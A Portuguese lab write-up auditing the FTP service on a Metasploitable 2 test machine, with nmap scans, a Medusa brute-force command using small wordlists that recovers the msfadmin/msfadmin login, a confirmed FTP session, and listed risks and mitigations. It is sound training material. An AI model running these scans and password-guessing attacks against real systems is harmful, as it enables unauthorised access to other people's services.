# 02 - Auditoria do Serviço FTP

## 1. Introdução

Neste cenário foi estudado o serviço FTP disponível no ambiente Metasploitable 2 (`192.168.56.101`).

O objetivo foi compreender o funcionamento do protocolo, identificar o serviço na rede e analisar seu mecanismo de autenticação.

## 2. Ferramentas utilizadas

- Kali Linux
- Nmap
- Medusa
- Cliente FTP

## 3. Reconhecimento do serviço

Foi utilizado o Nmap para mapear os hosts ativos e identificar portas abertas e versões de serviços:

```bash
nmap -n -sn 192.168.56.0/24
nmap -n -v -sV 192.168.56.101
nmap -n -sV -p 21,22,80,445,139 192.168.56.101
```

Principais serviços identificados no alvo (`192.168.56.101`):
- `21/tcp`: FTP (`vsftpd 2.3.4`)
- `22/tcp`: SSH (`OpenSSH 4.7p1`)
- `80/tcp`: HTTP (`Apache httpd 2.2.8`)
- `139/tcp` e `445/tcp`: SMB (`Samba smbd 3.X - 4.X`)

## 4. Análise de autenticação

Foram criadas wordlists simples (`users.txt` e `pass.txt`) e executado o ataque simulado de força bruta com o Medusa utilizando o módulo `ftp`:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

**Resultado obtido:**
- Credencial identificada: `msfadmin` / `msfadmin` (`[SUCCESS]`).

## 5. Validação de acesso ao FTP

Inicialmente foi testado o acesso manual com usuários inválidos (`admin` e `user`), que retornaram `530 Login incorrect.`.

Após a identificação da credencial válida pelo Medusa, o acesso foi confirmado pelo cliente FTP no terminal:

```bash
ftp 192.168.56.101
```

Com o login `msfadmin`, o servidor respondeu com `230 Login successful.`, abrindo a sessão interativa `ftp>`.

## 6. Riscos identificados no estudo

- Utilização de senhas fracas ou iguais ao nome de usuário.
- Ausência de proteção contra tentativas repetidas (rate limiting / bloqueio).
- Exposição de credenciais e dados em texto claro no FTP tradicional.
- Possibilidade de acesso indevido quando existem credenciais comprometidas.

## 7. Medidas de proteção

- Preferir SFTP ou FTPS em vez de FTP tradicional.
- Utilizar senhas fortes e exclusivas.
- Restringir o acesso ao serviço por firewall/IP.
- Monitorar registros de autenticação.
- Desabilitar contas desnecessárias.

## 8. Evidências

![Descoberta de rede e varredura inicial](../evidencias/ftp/inicio01.png)
![Portas e versões identificadas no alvo](../evidencias/ftp/inicio02.png)
![Conclusão da varredura de serviços](../evidencias/ftp/inicio03.png)
![Varredura detalhada em 192.168.56.101](../evidencias/ftp/inicio04.png)
![Serviços e versões em 192.168.56.101](../evidencias/ftp/inicio05.png)
![Tentativa FTP e Nmap em portas selecionadas](../evidencias/ftp/inicio06.png)
![Nmap direcionado e falha de login FTP](../evidencias/ftp/ftp01.png)
![Wordlists e execução do Medusa em FTP](../evidencias/ftp/ftp02.jpg)
![Credencial encontrada e login validado no FTP](../evidencias/ftp/ftp03.jpg)

## 9. Conclusão

O estudo do FTP permitiu compreender na prática como um serviço sem criptografia adequada e com credenciais fracas pode ser comprometido por ataques automatizados, reforçando a importância de protocolos seguros e políticas de senha.